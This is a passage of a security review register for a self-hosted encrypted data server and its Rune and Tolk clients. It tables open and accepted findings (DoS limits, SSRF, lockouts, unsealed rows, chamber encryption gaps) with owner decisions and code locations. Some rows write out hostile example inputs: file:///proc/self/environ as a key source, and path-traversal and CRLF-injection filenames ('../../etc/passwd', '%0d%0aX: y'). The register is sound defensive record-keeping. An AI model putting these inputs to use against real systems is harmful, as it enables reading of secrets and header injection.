| R4-3 | Low | Open | Owner decision | The stone starts on a version 4 database whose id columns are still INTEGER (made before DATA-5): the start compares the version number only; the failure is visible (an error on the first id above 2^31), nothing is corrupted (REVIEW.md 9.3) |
| R4-4 | Low | Open | Owner decision | During a mixed restart a stone from before DATA-5 (two-int advisory lock form, `objsubid = 2`) and one after it (bigint form, `objsubid = 1`) take different PostgreSQL lock spaces, so both can run the same claim (rotation, sanity check, MasterKey job) for a moment: duplicated work, not corruption (REVIEW.md 9.3) |
| TEST-2 | Low | Open **2026-12-10:** the flood test of `PeersTest` failed in four of six whole runs of eds-core on this machine (12.8 to 20.5 s against the bound of 10 s), and it stops `./eds.sh build --test` before FitNesse and the flow step. Fixed on `iteration/round-9` (dd8bc3fc: the bound is one for a stall, 120 s): the class ran green, 32 of 32, and so did the whole build with tests on 2026-12-10 (`./eds.sh build --test --no-sonar` at ef43fb44, exit 0). The second half of the row (EdsSlowReaderTest) is untouched, so the row stays for it. | Fix if cheap | Two tests carry a wall-clock bound which a loaded machine breaks: the flood test of the peers channel (10 000 ms for 100,000 pieces; 10146 ms at load 49, 15839 ms at load 66) and the 4500 ms bound of the slow readers test |
| AVAIL-4 / R6-HTTP-9 / R8-HTTP-8 | Low | Partly (703ce1c1, 996f91e0); rest: BLACKBOX4-9 | Accept | No read/idle timeout and no connection cap: slow-request (slowloris) connections stay open indefinitely |
| REV3-10 | Low | Partly (inc26, 2026-12-08: 38 of 118 markers removed, a ratchet test; the Sonar scan of 2026-12-09 reported no new violation in it); rest: `java:S3437` x16 and `java:S4926` (the Serializable decision), `java:S2925` x8 (Awaitility), the others each with a written reason | Fix if cheap | `@SuppressWarnings` remains in main code and tests, against the owner rule of none: 80 annotation lines (25 main, 55 test; 85 keys of rule and site) of 116 (36 removed, counted again in the source after the review of 2026-12-09; the commit message of inc26 says 39 of 119 and is off by one or two), each named with its reason in `eds-core/src/test/resources/allowed-suppressions.txt` (59 lines); `NoSuppressionsTest` fails on a new one and on a stale entry and pins the Sonar exclusions in the poms |
| INPUT-12 / R5-FEAT-9 / R5-BBOX-9 / R8-BBOX-12 | Info | Open (documented: df437d17); two owner questions | Owner decision | Assorted API behaviour which differs from the documentation |
| R6-HTTP-8b | Info | Open | Fix if cheap | The thumbnail path takes an upper-case path id raw and answers "could not be found" where the content path finds the object (the upload and the processing of a Data Object lower-case it since 2026-12-08; the unread body of a refused upload is R8-HTTP-11) |
| CRYPTO-9 / R6-BBOX-8 | Info | Partly (69da6e0b); rest: see details | Accept | Download token is a bearer secret in the URL query, valid 60 minutes by default |
| INPUT-10 / R2-HTTP-9 / R5-HTTP-10 / R6-BBOX-12 / R8-BBOX-11 | Info | Partly (bd227413: the anonymous `/version` answers the version and `persistent`, not the database or the ceiling, which need a Session; the contract declares no `Authorization` header); rest: the full OpenAPI document, and the health detail of the management port | Owner decision | The OpenAPI document is public, and the management port answers the health detail (database product, driver errors with host and port) to anyone who can reach it |
| AUTHZ4-10 | Info | Partly (the estimator of Wave 2); rest: the owner's answer | Owner decision | Dense scripts (CJK) are refused below 15 code points regardless of their entropy |

Accepted (a limit which is written down, by design, or accepted by the owner or by the small-group lens):

| ID | Severity | Why | Title | Where |
|---|---|---|---|---|
| AVAIL-3 | Medium | Accepted (owner, 2026-12-07: for 2.0, fix in 2.1 (authenticate in the upgrade); a rate limit by address in the proxy is the defence) | Pre-authentication WebSocket slots (256 global) can be held by anonymous clients, refusing real users | eds-core/.../socket/SocketHub.java (MAX_WAITING_FOR_AUTH, PreAuthSlots), SocketEndpoint.java |
| AUTH-2 | Medium | Accepted (owner, 2026-12-07: the lock stays off by default; the trade-off is written in SECURITY.md and RUNNING.md) | With the lock enabled, anyone can lock out any account, including the System Administrator | eds-core/.../model/CommonDao.java:beginAttempt, managers/AuthAttempts.java |
| AUTH-6 / R6-AUTHZ-2 / R8-AUTHZ-1 | Medium | Accepted (small groups: hostile demoted Circle Administrator needed; invitations expire) **2026-12-10:** found again; SECURITY.md says "A removal or a demotion counts at once", which a pending invitation contradicts. | A pending invitation outlives the rights of the one who issued it | ProcessMemberManager.inviteMember / processInvitation, InvitationEntity |
| ACCESS-2 | Medium | Accepted (small groups: hostile Circle Administrator needed; the Member can leave) **2026-12-10:** it is what makes R9-TOLK-1 reachable. | A Circle administrator can force any existing Member into a Circle without consent and chooses that Member's Circle secret | ProcessMemberManager.inviteMember -> addToCircle |
| CRYPTO-2 / R6-BBOX-16 | Medium | Accepted (owner, 2026-12-11: what is left is BLACKBOX4-3; a refusal of the starting source can break Kubernetes secrets, so no code; written in SECURITY.md, "The MasterKey source") | POST /masterKey reads its source URL before any passphrase check while the stone is locked or unclaimed: blind SSRF, timing oracle, block of the unlock path | MasterKeyManager.perform/readSecretWhileLocked/checkPermitted, jce/MasterKey source readers |
| CRYPTO-3 / R8-CRYPTO-2 | Medium | Accepted (owner, 2026-12-07: text sources are kept, the estimator of Wave 2 stays, the residue is accepted) | The MasterKey is not stretched and its key check value sits in the database: offline guess oracle for a weak MasterKey source | eds-core/.../jce/MasterKey.java (derive, stretch, kcv), MasterKeyManager setup |
| PEER-2 | Medium | Accepted (owner, 2026-12-07: the hold itself is the written limit, `SECURITY.md` "Several stones on one database"; the count and the log of the holder are fixed in 2656fff0, 613f7a46) | A database user can hold the advisory locks of the claims and so stop all rotations (and the sanity check) on all stones | peers/PostgresClaims.java, rotation/CircleRotations.java, peers/ClaimWatch.java |
| HTTP4-4 / BLACKBOX4-1 | Medium | Accepted (Q15, 2026-12-06: documented limit for 2.0; the parked fix is not taken) | The fair share of stream places is defeated by spreading the places over sources: one place per address keeps everybody else out | eds-core/.../stream/StreamLimit.java (fairShare); TrustedProxies key |
| DATA4-2 | Medium | Accepted (owner, 2026-12-07: for 2.0, fix in 2.1; needs a hostile Member and the non-default login lock; the NOWAIT delete of 58710626 is the reviewed fix) | Any Member can block every passphrase login of the stone for a minute at a time (own Member row held FOR SHARE while a delete of a Circle waits) | ProcessCircleManager.java:358-367; CommonDao.java:453-465, 1060-1086 beginAttempt |
| R5-CRYPTO-1 | Medium | Accepted (owner, 2026-12-07: documented in SECURITY.md, RUNNING.md and the RowSeal Javadoc; no freshness, so the model can freeze) **2026-12-10:** what the row seals leave open was found two more times: R9-FEAT-2, R9-DOC-1 (b); R9-CRYPTO-1 (the key rows) is closed and sealed since 2026-12-11. | Row seals have no freshness: an old sealed row put back with SQL is accepted (a removed or demoted Member regains access, also to data written after the removal) | jce/RowSeal.java:58-260; RowSealListener.java:62-72; RUNNING.md "Sealed rows and repairs" |
| R5-DATA-3 / R5-DATA-4 / R6-DATA-6 / R8-HTTP-5 | Medium | Accepted (owner, 2026-12-07: a stalled upload is held until the 60 s read timeout of the HTTP layer; R6-DATA-6 is covered by the pool reserve; the write limit and the lock timeout are done) | Writes have places and a lock timeout, so waits for a row can no longer hold the pool; what remains: a stalled upload holds its place, row locks and connection until the 60 s stop; the pool budget is not counted for the fixed connections | UploadDataManager.java (the body is read inside the transaction); PacedInput.counted; application.properties (pool) |
| AVAIL-2R | Low | Accepted (2.0, by the owner; 2.1 candidate; 00b80d9b) | The login delay no longer slows parallel guessers: their pace is the passphrase places' (about 5 a second per source, 5 to 40 stone-wide), and a sustained flood from a shared address still fills that source's share of the places | eds-core/.../managers/LoginDelay.java, AbstractManager.verifyRequest/settleDelay, jce/PassphraseLimit.java |
| AUTH-4b | Low | Accepted (owner, 2026-12-07; SECURITY.md, "Acts which need the passphrase in the request") | The acts which don't ask for the passphrase again (a chamber key swap by setSecrets or alterSecret, removeTrustee, rotateCircle, content and files, features and Data Types, the status keys): a stolen Session can do them until it expires, on the Circles and with the rights of its Member. The acts which give durable access or destroy data do ask (AUTH-4, fixed in two commits: the stone, then Rune, Tolk and the removal of the five resource operations which can't carry a passphrase) | SECURITY.md; ProcessMemberManager, ProcessCircleManager, ProcessTrusteeManager |
| ACCESS-3 / R5-AUTHZ-8 | Low | Accepted (small groups: Members know each other; only Members see the list) | Every Member sees every account, including pending invitations, the first administrator and who must still change the passphrase | eds-core/.../managers/FetchMemberManager.java:perform (list branch) |
| OPS-6 | Low | Accepted (small groups: operations, parked) | Failed logins, locks and busy answers leave no audit trail | services/CommonService.runRequest, managers/AuthAttempts.java, LoginDelay.java |
| R2-HTTP-6 | Low | Accepted (owner, 2026-12-07: for 2.0, fix in 2.1 (authenticate in the upgrade); a rate limit by address in the proxy is the defence) | Many sources holding one pre-AUTH WebSocket place each keep every real user out of the live channel | eds-core/.../socket/PreAuthSlots.java (eviction rule); SocketHub.java |
| R2-DATA-8 / R6-CRYPTO-17 | Low | Accepted **2026-12-10:** a NullPointerException stops the whole batch too: R9-CRYPTO-6 (a). | One row which fails (seal or AAD) stops the MasterKey replacement for good | eds-core/.../managers/MasterKeyRotationManager.java (rewrap, stale) |
| BLACKBOX3-7 | Low | Accepted (owner, 2026-12-11: with CRYPTO-2; the claim refuses a source which group or others may read, 69da6e0b; the rest is BLACKBOX4-3) | The claim of a fresh stone accepts a world-readable system file (e.g. /etc/os-release) as its MasterKey source | eds-core/.../managers/MasterKeyManager.java (claim path); jce/MasterKeyFileMode.java |
| AUTHZ4-4 / R6-AUTHZ-10 | Low | Accepted (small groups: the claimed bypass of the delay does not exist for existing accounts, the delay of the stored name is recorded with its real key; since 00b80d9b no place is held while a delay is slept; reviewed 2026-12-04 and 2026-12-05) | A name given with a Unicode space takes a fresh turn of the login delay (before 00b80d9b it then waited for the account's turn while holding a passphrase place) | AbstractManager.java (`verifyRequest`, `failedAttempt`); LoginDelay.java |
| HTTP4-7 / BLACKBOX4-10 | Low | Accepted (documented: 9981f470; the 408 and 411 answers keep returnCode 406 in the body) **2026-12-13:** see R10-BBOX-2 (a bare 400 or 404 for malformed typed input). **2026-12-10:** see R9-HTTP-3 (b). | The answers of the body reception and of failures don't match the contract (408/411 with returnCode 406, no 408/411/413/503 in openapi, raw constraint violation) | BodyReceiver.java:268-269; BodyLimit.java:165-167; FailureMapper; openapi.json |
| DATA4-3 | Low | Accepted (small groups: two administrators deleting each other; nothing lost) | Two administrators who delete each other deadlock; the Stone Administrator's deletion is the one rolled back | eds-core/.../managers/ProcessMemberManager.java:907-932 processDeleteAsAdmin |
| BLACKBOX4-3 | Low | Accepted (small groups: only the operator with the claim code names the source) | The claim accepts file:///proc/self/environ as the MasterKey source: the key is the stone's environment | eds-core/.../jce/MasterKeyFileMode.java:61-113; MasterKeyManager claim path |
| BLACKBOX4-9 | Low | Accepted (small groups: sustained outside attacker, temporary; no header deadline in Vert.x) | Request headers have no deadline: a trickled header keeps a connection for ever | HTTP layer settings (EDS_HTTP_IDLE_TIMEOUT); eds-quarkus/.../BodyReceiver.java |
| T3-1 | Low | Accepted | A Session whose lookup checksum was made with the old MasterKey but whose crypto was sealed with the new one is not ended | eds-core/.../model/CommonDao.java:1028 (removeSessionsNotSealedWith); managers/ProcessMemberManager.java:488,496 |
| T5-1b | Low | Accepted (owner, 2026-12-07; SECURITY.md, RUNNING.md "Behind a Reverse Proxy") | A Data Type or a status key named `.` or `..`, or with a component `.` or `..` between `/` (`a/../b`), can't be addressed by path (`PUT` and `DELETE /dataTypes/{typeName}`, `DELETE /status/keys/{label}`): a router resolves such a name, and `PlainPath` refuses it with 400 (`.` and `..` never worked). An escape of an unreserved character in a name (`%44`; Java's `URLEncoder` writes `~` as `%7E`) is refused, as neither Rune nor Tolk writes one; a base address ending in a slash (`//api/v1`) is refused too. A proxy which decodes twice or decodes overlong UTF-8 is not modelled. Closes T5-1: the stone refuses every non-plain spelling of an API path itself, so no proxy matters for the slow-body slots; Caddy keeps a GET or HEAD with a body buffered (no leak), other proxies, HTTP/2 and other nginx versions are untested. A fix of the names would be a NameRule change (a model change) for names nobody uses | eds-quarkus/.../PlainPath.java; SECURITY.md |
| NEW-6 / R5-CRYPTO-7 / R6-CRYPTO-3 / R8-CRYPTO-3 | Low | Accepted (small groups: several stones on one database during a MasterKey replacement; nothing lost) | An invitation issued behind the flip on a stone that has not switched keeps an old-version HMAC salt: the invitee can't join and the name is blocked for 7 days | eds-core/.../managers/ProcessMemberManager.java:329; MasterKeyRotationManager.java:404-420 (retire) |
| NEW-7 | Low | Accepted (owner, 2026-12-07: a request must run over 90 s across a flip; a written limit) **2026-12-10:** the same family: R9-CRYPTO-5. | Values sealed by request paths behind the flip are covered only up to the retire commit: one which commits >90 s after the flip stays unreadable | MasterKeyRotationManager.java:404-420 (retire); members salt/private_key/recovery_key, trustee/invitation circle_key, row seals |
| TOPIC9-1 | Low | Accepted (small groups: rolled back, nothing damaged, needs a Member deletion and a Circle deletion at the same moment) | A Member deletion running at the same moment as a Circle deletion can answer DATABASE_ERROR instead of passing over the Circle (the Circle is gone between the trustee query and its eager load) | CommonDao.findList; ProcessMemberManager (delete of a Member) |
| R5-HTTP-7 / R5-FEAT-7 / R6-HTTP-13 / R8-HTTP-6 | Low | Accepted (documented: 9981f470; answers of the HTTP layer without an EDS body are named in the overview) | Answers of the HTTP and REST layer which carry no EDS body or the wrong shape: 400, 404, 405, 414, 415 and 431 with an empty body, a malformed numeric query parameter answers a bare 404, and the HTML 404 of `/api/v1/%2e%2e/x` has no API headers | BodyLimit.refuse; BodyReceiver; FailureMapper; CircleFeatureService.getEntries/getEntryCount; StatusService.getStatus |
| R6-HTTP-7 / R8-FEAT-11 | Low | Accepted (small groups: needs many concurrent large reads, a hostile Member or a very large Circle; temporary; the exposure is not larger than before; regression of 996f91e0) **2026-12-10:** found again (a page of 200 entries with content). | Responses with inline content and pages of entries are built whole in memory with no response budget, and the body budget counts its own bodies once while holding them twice | FetchDataManager.readSmallDataObject :199-229 (decrypted byte[], then Base64 in the JSON); FeatureManager.entries with Constants.MAX_ENTRY_PAGE 200 and a 70000-byte kind; SocketHub MAX_PENDING_SENT 32 M characters (:135, :1425); ContentCopier.copyInMemory; BodyReceiver.Pending.arrived :290-298 |
| R6-DATA-9 | Low | Accepted (documented: 82078a19; a bare dataName takes the newest metadata row of that name over the Member's Circles, and with a circleId the answer is 403 if it is in another Circle) | A lookup of a Data Object by bare `dataName` takes the newest object of that name over all Circles of the Member | MetadataEntity.java :50-57 (`metadata.findByMemberAndName`, `order by m.id desc`, no Circle or folder condition); DataDao.java :291; FetchDataManager.java :137 |
| R8-HTTP-2b | Low | Accepted (owner, 2026-12-07; written in SECURITY.md and RUNNING.md) | An authenticated connection can hold one unfinished message of up to 256 Ki characters (about 512 KiB, more with buffer capacity) for as long as it lives (no timer for a message under way); one frame of up to 256 KiB is also held by the WebSocket layer before the count. R8-HTTP-2 itself is fixed: the endpoint counts the characters of a message over its fragments, 64 Ki before AUTH, 256 Ki after, close 1009 | SocketEndpoint.java; SECURITY.md accepted limits |
| R8-FEAT-8 | Low | Accepted (written limit, cce255e5: FEATURES.md, features.md, openapi.json; re-opened part (d) of R5-FEAT-5 / R6-FEAT-4) | Entries of a kind which a replaced declaration no longer has can be neither changed, removed nor pruned | FeatureManager.java :734-740 (`kind`, called by `changeEntry`, `removeEntry`, `closeEntry` with the stored entry's kind), `prune` (walks declared kinds only) |
| R8-DATA-4 | Low | Accepted (owner, 2026-12-07) | Concurrent changes of the keys or the passphrase of one account answer 401 "Cannot authenticate" for a right passphrase | AbstractManager.java :533-547 (`lockAndRereadMember` returns false when the salt or keys changed meanwhile); ProcessMemberManager.java :633-635 (`updateMember`), :780-782 (`rotateKeys`); the first choice (cd8fd0bb) is one more way into the same branch |
| R8-BBOX-4 | Low | Accepted (owner, 2026-12-07: the body is sent before the stone sees the request; clients use the https URL (RUNNING.md, EDS_PUBLIC_HOST)) | With a certificate and EDS_PUBLIC_HOST, a plain-HTTP API request is answered 308 after its body (the passphrase) was sent in the clear, and the client repeats it over HTTPS without any sign | TransportPolicy.java, SecureTransport.java (703ce1c1); application.properties and RUNNING.md (the description of the default) |
| R8-BBOX-8 | Low | Accepted (small groups: needs a few hundred thousand anonymous requests; a log copy is easy to keep; SUSPECTED, not run to the end) | An anonymous client can fill the rotating log with one INFO line per request and push the claim code banner out | CommonService (`<endpoint> completed in ... ms` / `rejected: no Session token` at INFO for every request); `stone` (`QUARKUS_LOG_FILE_ROTATION_MAX_FILE_SIZE=10M`, `MAX_BACKUP_INDEX=5`) |
| REV-N3 | Low | Accepted (owner, 2026-12-07) **2026-12-10:** and a rotation which fails is offered again at every request: R9-CRYPTO-2 (the integrity failure of a key or Trustee row is closed by R9-CRYPTO-1). | One Trustee whose stored public key can not be read aborts the whole Circle Secret rotation, with no isolation per Trustee and no alarm | RotationManager.java :157-172 (`wrapCircleKey(trustee.getMember(), ...)` for every Trustee in one transaction); MemberKeyPair.fromArmored (a null is not covered by its catch) |
| REV4-1 | Low | Accepted (unsealed by decision: no authority gained, and the ids 1 to 4 are checked by name at load) **2026-12-10:** a consequence which was not weighed: R9-FEAT-2. | `eds_datatypes` beyond the ids 1 to 4, `datatype_value`, `media_type` and the names are not covered by a seal; the name check of ids 1 to 4 runs only when a type is loaded as an entity (not for HQL `m.type.name` or the status counts); an insert under a metadata row while the rotation job holds its batch is not tested on PostgreSQL | DataTypeEntity.java, MetadataEntity.java (ff748543) |
| R4-1 | Low | Accepted (owner, 2026-12-07: needs a deleted chain root and two simultaneous invitations; the limits are soft protection) | When the root account of an invitation chain is deleted, `lockTheChain` falls back to the requester's own row, so two chain members hold different locks and can both pass the count before either inserts: the 20 pending / 10 an hour limits can be exceeded for a moment (REVIEW.md 9.3) | ProcessMemberManager.java :344-349, :355-373; CommonDao.java :448-456 |
| CRYPTO-6 / R5-CRYPTO-5 / R5-CRYPTO-10 / R6-CRYPTO-11 / R7-CRYPTO-1 / R8-CRYPTO-4 | Info | Accepted (documented: 82078a19; the secrets in memory are not wiped: the JCE key spec, the next MasterKey and the rotation Circle Secrets are named) | Secrets are not wiped from the heap | jce/Crypto.java derivePasswordKey (PBEKeySpec), jce/MasterKey, RotationBean |
| CRYPTO-8 / R5-CRYPTO-8 | Info | By design | What the database shows without the MasterKey: names and exact sizes in clear | eds-core/src/main/resources/META-INF/eds-schema.sql (eds_metadata.name, sizes) |
| INPUT-8 | Info | By design | Display names can copy another Member's name | ProcessMemberManager.applyDisplayName, AbstractRequest.checkValidDisplayName |
| R2-DATA-12 / R6-CRYPTO-14 | Info | Accepted (owner, 2026-12-07: an operator switch; RUNNING.md already says once and to remove it afterwards) | EDS_RESEAL_ON_START reseals at every start while it is set | eds-core/.../ManagementBean.java (loadMasterKey); model/RowResealer.java (requested) |
| TOPIC1-2 | Info | Accepted (the missing-folder answer of updateData stays: unifying it would turn a 409 into a 404, a contract change after the model freeze; owner question open, the default stands) | A missing target answers differently on update than on add, copy and move, and differently from a non-folder target | eds-core/.../managers/ProcessDataManager.java:555-562 (checkFolder) vs :437-441 (findParent) |
| TOPIC1-4 / R6-DATA-5 | Info | Accepted | The other parts of DATA4-4's suggested fix are not in this change (existing bad rows, 23503 answered as retry) | eds-core/.../services/ConflictFailures.java:44; no sanity check for rows under a non-folder |
| R5-FEAT-8 | Info | Accepted (a Data Type value is not checked as a media type: it is a label the Member chooses, nothing reads it as one; checked 2026-12-04) | Data Type values are not checked as media types | ProcessDataTypeManager.doProcess; ProcessDataTypeRequest |
| R5-BBOX-10 / R8-DATA-5 | Info | Accepted (documented: 9981f470; Hibernate's warning stays: it is the only trace of the cause of a real database failure, the knob to silence it is documented) | The log lines of a lost name race carry names and the full SQL | Hibernate logger org.hibernate.orm.jdbc.error at WARN (application.properties) |
| DOC5-6 | Info | Accepted (documented: 9981f470; a code change would turn 404 into 595, a contract change after the model freeze) | A name or label which exists already is answered IDENTIFICATION_WARNING (404): status keys, entries, Circles and Data Objects, while an account name gets CONSTRAINT_ERROR | StatusManager.java:177; FeatureManager.java:843; ProcessCircleManager.java:302; ProcessDataManager.java:522 |
| R6-AUTHZ-13 | Info | Accepted (small groups: documented in members.md; a fix needs a delete and a lock in two more places, and the block lasts at most until the hourly sweep) | An expired invitation which is not yet swept blocks createMember and a rename to its name with "already exists" | ProcessMemberManager.createMember :208 and updateOwnAccountName :711 (`findMemberByName != null`, no exception for an expired invitation) against inviteMember :271-272 (has it); the sweep is SanityManager.clearExpired, hourly (and wrong east of UTC, R5-FEAT-1) |
| R6-HTTP-11 | Info | Accepted (small groups: observability only; regression of 703ce1c1, 996f91e0) | The status and the log are blind to the refusals of the first HTTP layer (413, 408, 503, the redirect and 426), and short-lived under a flood | BodyLimit.refuse, BodyReceiver, SecureTransport.check (Vert.x filters) against StatusFilter (JAX-RS, counts only what reaches it); CommonService.runRequest logs INFO per request (:174); log rotation 10M x 5 (accessories/podman/stone :1333-1336, eds.sh :860-863) |
| R6-HTTP-15 | Info | Accepted (small groups: the cost is probably small (not measured); a single frame is capped at 256 KiB and decoded in full before the hub counts it) | The first WebSocket frame is parsed in full, with numbers of any length, before the AUTH is looked at | SocketCodec.parse :55-89 (every field, `longValueExact`); SocketHub.handleFirst :671-685; MAX_PENDING_RECEIVED_BEFORE_AUTH 64 KiB (:152; a single frame up to 256 KiB is decoded before it counts) |
| R6-DATA-8 | Info | Accepted (small groups: negligible: only a RuntimeException in the listener leaves a live connection LISTENing (an SQLException normally means a dead connection, which Agroal drops)) | The listening connection goes back to the pool still LISTENing when the loop ends with an exception | peers/PostgresPeers.java :177-203 (`listen`: try-with-resources on `source.open()`, no UNLISTEN; `close()` :165); DatabaseProducer.connectionSource :112-115 (pooled Agroal connections) |
| R6-DATA-10 | Info | Accepted (small groups: the intended design of 00ae132a, a cost not a defect; the load test numbers decide; regression of 00ae132a) | All writes which add stored bytes serialise on the one `eds_versions` row | CommonDao.lockStoredBytes :713, lockForTheFirstAccount (both `select ... from VersionEntity` FOR UPDATE); StorageCeiling.confirm :94 |
| R6-DATA-12 | Info | Accepted (small groups: H2 is the test system; the reviewer says itself it is no problem) | The sanity job is exclusive only where a Claims source is installed (PostgreSQL) | SanitizerSchedule.runSanitizing (`Claims.tryClaim(Claims.SANITY, 0)`); PeerStartup.java :80 (Claims installed only for PostgreSQL) |
| R6-DATA-13 | Info | Accepted (small groups: negligible: the first window is under the 5 s grace of the retiring secret, the second is cleared by the peers message and on a gap) | Two small windows: a rotation between the Trustee read and the content read of an inline fetch, and a status key in `validKeys` after a withdraw | FetchDataManager.readSmallDataObject :199-232 (content in one statement; RotationBean.GRACE_MILLIS = 5000); StatusBean (`KEY_WITHDRAWN` handler :111; unknown tokens fall through to the Session check) |
| R6-FEAT-5 / R8-FEAT-6 | Info | Accepted (the chain is bounded: db3c8760, 9c1b7aac; the foreign key on about_id is a schema change after the freeze and stays a documented limit, 82078a19; owner question open, the default stands) | The depth cap of 16 leaves orphans and weakens the closed check, and `about_id` has no foreign key | FeatureManager.java :99 (MAX_DEPTH), :774 (`refuseClosed` stops at 16), :883 (`remove` stops at 16); eds-schema.sql :684 (`about_id INTEGER`, no foreign key) |
| R6-FEAT-10 | Info | Accepted (small groups: needs a corrupted row (database write access or disk damage); the sanity check already reports it) | A damaged entry content is answered as success with `content: null` | FeatureManager.java :1098-1111 (`content()` catches RuntimeException and returns null), :591-598 (the single read the same) |
| R6-FEAT-11 | Info | Accepted (small groups: tests only; they belong to the fixes of R5-FEAT-2, R5-FEAT-3, R5-FEAT-4, R5-FEAT-5 and R5-FEAT-6) | Test gaps of the feature code: no test for a concurrent prune, a removed Member, a replaced declaration with entries, a chain deeper than 16, the REST rate, ageing on PostgreSQL | eds-core/src/test/java/net/haugr/eds/core/FeaturesTest.java |
| R6-BBOX-14 / R8-AUTHZ-4 | Info | Accepted (documented: 82078a19; a configured claim code is only length-checked and the claim costs one passphrase derivation per guess) | An operator-chosen claim code is only length-checked, and claims are guessed at passphrase speed on an unclaimed stone | ClaimCode.java :63, :159 (MIN_LENGTH 16); MasterKeyManager.java :887-889 (`refused`), :893 |
| R7-HTTP-2 | Info | Accepted (cosmetic: a second `Connection: close` line on a refused body; which layer writes it was not run; if it exists it comes from BodyReceiver, 996f91e0) | A body refused by BodyLimit or BodyReceiver may carry the header `Connection: close` twice | BodyLimit.java:212; BodyReceiver.java:299 |
| R7-BBOX-2 | Info | Accepted (inert: the stone-only build has no web app, so the filter only decorates the stone's own 404 page) | The security-header filter of the web app (CSP of Rune) is also wired in the stone-only build, where it answers the 404 page of paths outside /api and /q | application.properties :142-149 |
| R8-BBOX-9 | Info | Accepted (negligible: browsers and curl sanitise the name; only a hand-written client which trusts `filename=` is exposed; the `filename*=UTF-8''...` part is encoded correctly and control and bidi characters are refused by the name rule, so there is no header injection) | `Content-Disposition` `filename=` keeps path separators and percent sequences of the Data Object name (`../../etc/passwd`, `%0d%0aX: y`, `na;me=x`) | DataService content response, ContentPolicy.java :73 (the builder of the plain `filename=`) |
| R8-FEAT-10 | Info | Accepted (small groups: only the Stone Administrator writes declarations; nothing is lost, the declaration says what the last key says) | A duplicate key in a feature declaration is silently resolved (the last one wins), and `keep: "age:+5"` and rule names in any case are accepted | FeatureDeclaration.parse / readObject (Parsson accepts duplicate keys; `Long.parseLong` takes a plus sign); FEATURES.md ("Unknown fields are refused, so a mistyped rule is never silently no rule") |
| R8-FEAT-12 | Info | Accepted (documented open decision; needs a hostile Member; the ceiling bounds the storage) | The REST API has no quota or rate per Member for entries; the stone-wide ceiling is the only bound | FEATURES.md "Open decisions" (:575); only the socket has budgets (`SocketHub` ENTRY_BURST, ENTRY_RATE); `StorageCeiling` |
| R8-FEAT-13 | Info | Accepted (cosmetic or needs an install order which the stone does not control) | Small items of the feature code: the name length counts UTF-16 units; `?after=abc` answers an empty 404; the unknown kind is echoed; a folder named like a feature the stone does not offer yet | FeatureManager.name; the query parsing of the entry listing; the error for an undeclared kind; the folder rule of the feature folders |
| R8-HTTP-7 | Info | Accepted (small effect: Rune reconnects) | A WebSocket gets no close frame when the stone stops | quarkus.shutdown.timeout=30S; SocketHub.shutdown() (@PreDestroy) |
| R8-HTTP-9 | Info | Accepted (hardening: content is encrypted by the chamber clients, only the Session token and metadata travel under TLS alone) | The stone offers the hybrid SecP384r1MLKEM1024 (and secp384r1), Tolk prefers it; browsers (Rune) rarely offer it, so their sessions use secp384r1 | application.properties (quarkus.tls.stone); the browser's own TLS stack |
| R8-HTTP-10 | Info | Accepted (low value: the answers say "try again shortly") | No `Retry-After` on any 503 answer (the body gate, the stream places, SERVICE_BUSY) | BodyReceiver.refuse(), StreamLimit busy answers, FailureMapper (SERVICE_BUSY) |
| REV-N4 | Info | Accepted (small groups: no async consumer exists) | The limits by source fall back to "no source" when the request context is not active: BodyGate allows and LoginDelay is not keyed | SourceFilter.current() :108-115 (returns null without an active request context) |
| R8-HTTP-11 | Info | Accepted (no thread is held (the HTTP layer drains the body); only a descriptor, which the idle timeout ends) | A refused upload or thumbnail request does not carry `Connection: close`: the connection stays open and swallows the unread body | DataService.uploadContent; BodyLimit.check (uploads skip the pre-check) |
| R5-DATA-2d | Info | Accepted (small groups: rolled back, nothing damaged, a window of milliseconds; proposal, the owner may overrule) | Three paths still meet a row which another request removed meanwhile with a stale-row failure or a plain read: the read of the Circle Secret of a Trustee, the marking of Circles of a deletion, and the removal of a Session by a logout which meets another logout or the removal of an expired Session; each ends as a busy answer and a retry works | FeatureManager.circleSecret(trustee); lockAndMarkCircles; CommonDao.removeSession(entity) (logout, expired Session) |
| R5-DATA-7b | Info | Accepted (small groups: the next download marks it; proposal, the owner may overrule) | A download of damaged content whose mark is skipped (the row is held, the content was replaced, or the mark threw) no longer raises the failed count of the sanity report; the mark of the rotation job still has the residual of an upload in flight across the start of a rotation | ShareBean.markDamaged; RotationDao.markFailedOnKey (Javadoc) |

### Chambers (the convention both clients share)

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R9-E2E-1 | High | Tolk improvements (T9) and Rune | checked twice | Tolk does not encrypt the names of files and folders in a chamber, and neither client sends a Name Key |
| R9-E2E-2 | High | Fix first (Rune) | checked twice | The removal of a member often leaves the key of a chamber unchanged, without a word: always in Tolk's TUI, in several cases in Tolk's CLI and in Rune |
| R9-E2E-3 | High | Decided (owner, 2026-12-13) | checked twice | A stone which lies turns a chamber into a plain room on a device which has not seen it yet, and the member writes in clear |
| R9-E2E-4 | Medium | Partly fixed: (d) merged (a355258a, 2026-12-13); what is left is the pairing of a name with its content, a limit of the stone | reviewer | The content of a file in a chamber is sealed with an empty context, so a stone can serve file A of a chamber as file B of the same chamber (what is left of the lying-stone list) |
| R9-E2E-5 | Medium | Fix if cheap | reviewer | States of a chamber from which neither client finds its way back |
| R9-E2E-7 | Medium | Own ticket (follow-up of R9-E2E-6; touches the upload path: a 15 minute load test) | checked twice | The stone does not refuse clear content in a chamber, nor a copy or move of content between a chamber and a room, also the same chamber |
| R9-E2E-3b | Medium | Decided (owner, 2026-12-13) | checked twice | A device which has never seen a chamber still takes it for a room when a lying stone leaves out both the flag and the shared value |

### Rune

Found on 2026-12-10 and 2026-12-13:

| ID | Severity | Relevance | Checked | Title |
|---|---|---|---|---|
| R9-RUNE-1 | Medium | Fix first (proposal) | checked twice | An open Rune keeps the key of a chamber it has read once: after a key change by another device it goes on writing under the old key |
| R9-RUNE-2 | Medium | Fix if cheap | checked twice | The chat: a pane which is hidden counts as read to its end, and what is typed while a file uploads is sent as that file's caption |
| R9-RUNE-3 | Medium | Fix if cheap | checked twice | The calendar: one entry written by hand takes the calendar of the room from everybody, and a call planned for the room is announced to nobody |
| R9-RUNE-4 | Medium | Fix if cheap | reviewer | Writes of several steps take the room from what the pane shows now, not from where the act began; panes show the data of the room before |
| R9-RUNE-5 | Medium | Fix if cheap | reviewer | Location: the choice to report survives leaving the room, and nothing outside the pane shows that this device reports |
